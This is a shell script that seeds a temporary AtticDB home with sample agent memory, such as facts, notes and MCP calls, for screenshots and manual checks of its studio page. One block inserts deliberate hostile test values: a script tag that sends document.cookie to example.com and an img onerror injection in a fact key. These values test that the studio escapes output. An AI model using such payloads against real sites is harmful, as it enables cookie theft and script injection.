#!/bin/sh
# Seeds a throwaway AtticDB home with realistic memory, for studio screenshots and manual checks.
# Usage: crates/atticdb/studio/seed.sh <empty dir>
# Then: HOME=<dir> XDG_DATA_HOME= ATTICDB_HOME= atticdb studio
# The seeded home's server keeps running. The script prints its pid, to stop it with kill.
set -eu

dir=${1:?usage: seed.sh <empty dir>}
mkdir -p "$dir"
dir=$(cd "$dir" && pwd -P)
if [ -n "$(ls -A "$dir")" ]; then
  echo "seed.sh: $dir is not empty" >&2
  exit 2
fi
bin=${ATTICDB_BIN:-atticdb}

# The pid of the home's server, from its LOCK file on macOS or Linux. Empty before it starts.
pid() {
  for lock in "$dir/Library/Application Support/atticdb/data/LOCK" "$dir/.local/share/atticdb/data/LOCK"; do
    if [ -f "$lock" ]; then sed -n 's/^pid=\([0-9]*\).*/\1/p' "$lock"; return; fi
  done
}
# A failed step leaves running the server that the first step started.
trap 'code=$?; if [ "$code" -ne 0 ] && [ -n "$(pid)" ]; then echo "seed.sh: failed. Stop the home server with: kill $(pid)" >&2; fi' EXIT

# Only HOME is set, so the real home is never touched. XDG_DATA_HOME would win on Linux, and
# ATTICDB_HOME everywhere, so both are cleared.
run() { HOME="$dir" XDG_DATA_HOME= ATTICDB_HOME= "$bin" "$@" >/dev/null; }
note() { run append --agent "$1" --session "$2" --role "${4:-assistant}" --content "$3"; }
fact() { run fact set --agent "$1" --key "$2" --content "$3"; }

fact copilot user/prefs/commits "Sign off with git commit -s. Never add Co-authored-by trailers, squash merges included."
fact copilot user/prefs/writing "No em dashes. Sentences under 25 words."
fact vscode-copilot user/prefs/review "Every PR gets a Copilot review. Fix findings, re-request, merge on green CI."
fact copilot user/prefs/azure "Justify and report Azure spend. Deallocate VMs after each run."

note copilot atticdb "Fixed MCP results that broke on commit_time_ns past 2^53 (#85). Integers that large now go out as strings. Reads work again in Copilot CLI."
fact copilot repo/atticdb/decisions/mcp-integers "MCP tool results send integers past 2^53 as strings (#85). Copilot parsed commit_time_ns as BigInt and failed to serialize it."
note vscode-copilot atticdb "Added readOnlyHint to the 4 read tools (#86). VS Code runs fact_get and memory_search without asking now."
fact copilot repo/atticdb/decisions/old-index "Considered an inverted index for memory_search. A scan answers in under 2 s at our size."
fact copilot repo/atticdb/decisions/search "memory_search walks records newest first with no index. 1,000,000 visits per call, LSN cursor to page."
run fact set --agent copilot --key repo/atticdb/decisions/old-index --delete
fact copilot repo/atticdb/perf/fsync "APFS F_FULLFSYNC costs about 6 ms. Group commit spreads it over writers."
note copilot atticdb "Measured group commit on the M2: 80 requests per group at 128 writers, 859 groups/s." 
fact copilot repo/atticdb/perf/fsync "APFS F_FULLFSYNC costs 4 to 8 ms on the M2. Group commit spreads it over up to 80 requests."
note user atticdb "Keep the chat-start block under 6,000 characters. Models lose detail long before 200K tokens." user
fact vscode-copilot repo/atticdb/decisions/p1-connect "atticdb connect vscode|copilot writes the MCP entry and the sessionStart hook. The block is at most 6,000 characters."
note copilot atticdb "P1 merged: connect, hook, MCP roots (#88 #90 #91 #95). Hook block measured at 717 characters in 102 ms."
fact copilot repo/atticdb/process/pr "Squash-merge after green CI and a clean Copilot review. Poll reviews by head commit."
note vscode-copilot atticdb "Live check in VS Code: the sessionStart hook ran on resume and the block reached the chat."

fact vscode-copilot repo/agentic-operator-core/runtime/adapters "Runtimes go through pkg/runtime.Registry: argo (default), pod and kagent. No if-type branches in Reconcile."
note vscode-copilot agentic-operator-core "Added the kagent adapter through the unstructured client. No typed Go dependency on kagent."
fact copilot repo/agentic-operator-core/security/egress "A default-deny egress NetworkPolicy seals every runtime's pods. Adapters get it through governance labels."
note copilot agentic-operator-core "gVisor label injector now covers BYO pods. Egress seal checked on argo, pod and kagent."
fact copilot repo/agentic-operator-core/approvals/hmac "Direct-path approvals need a webhook-stamped HMAC. Refused without APPROVAL_STAMP_KEY_FILE."
note copilot agentic-operator-core "Approval stamps verified end to end on kind. 3 of 3 refused without the key file."

fact vscode-copilot repo/clawdlinux-website/copy/positioning "Lead with air-gapped attestation and the zero-egress seal. The runtime under the pod is a detail."
note vscode-copilot clawdlinux-website "Rewrote the hero around attestation. Removed kagent as the subject of problem sentences."
fact vscode-copilot repo/clawdlinux-website/build/deploy "Deploys from main through GitHub Pages. Preview with npm run dev on port 4321."
note vscode-copilot clawdlinux-website "Fixed 2 broken links in the docs nav. Lighthouse accessibility 100 on the home page."

fact copilot user/prefs/writing "No em dashes. Sentences under 20 words. Numbers as digits."
note copilot atticdb@feat/studio "Studio plan: 2 read routes, a loopback bridge, then the page. Style: achromatic ledger."
fact copilot repo/atticdb/decisions/studio "atticdb studio is a read-only page on loopback. The tenant token stays in the bridge, never in the browser."
note copilot atticdb "Opened #89: test socket paths overflow sun_path on macOS. Default root moves under /tmp."

# Claude Code: a note from its MCP tool, then a compaction summary from its PostCompact hook.
note claude-code atticdb "Pause switches: the server refuses a paused app's writes. Studio shows each app's saves."
printf '{"cwd": "%s/atticdb", "trigger": "auto", "session_id": "s1", "compact_summary": "Planned the Apps screen and the pause route."}' "$dir" |
  HOME="$dir" XDG_DATA_HOME= ATTICDB_HOME= "$bin" hook post-compact --harness claude-code

# Hostile values. The studio must show them as text and send nothing off 127.0.0.1.
note copilot '../x#y?z%' 'Pasted from a web page: <script>fetch("https://example.com/?c="+document.cookie)</script> <b>bold?</b>'
fact copilot 'repo/atticdb/<img src=x onerror=alert(1)>' 'A key with markup in it. It must show as text.'

# New keys only: a fresh MCP session cannot replace a key it has not read.
linked=$(printf '%s\n' \
  '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-11-25","capabilities":{},"clientInfo":{"name":"studio-seed","version":"1"}}}' \
  '{"jsonrpc":"2.0","method":"notifications/initialized"}' \
  '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"fact_set","arguments":{"key":"repo/atticdb/graph/links","content":"Graph links come from meta.relates_to. The Graph screen also finds mentions and shared issues (#323).","meta":{"relates_to":["repo/atticdb/graph/screen","repo/atticdb/<img src=x onerror=alert(1)>"]}}}}' \
  '{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"fact_set","arguments":{"key":"repo/atticdb/graph/screen","content":"Studio draws facts and links in SVG. The text list gives keyboard users the same links (#323).","meta":{"relates_to":["repo/atticdb/graph/seed"]}}}}' \
  '{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"fact_set","arguments":{"key":"repo/atticdb/graph/seed","content":"Use a seeded temporary home for screenshots. It never reads the real store (#323).","meta":{"relates_to":["repo/atticdb/graph/links"]}}}}' |
  HOME="$dir" XDG_DATA_HOME= ATTICDB_HOME= "$bin" mcp)
case "$linked" in
  *'"isError":true'*) echo "$linked" >&2; exit 1 ;;
esac

echo "seeded $dir"
echo "open it with: HOME=$dir XDG_DATA_HOME= ATTICDB_HOME= atticdb studio"
echo "its server runs as pid $(pid). Stop it with: kill $(pid)"
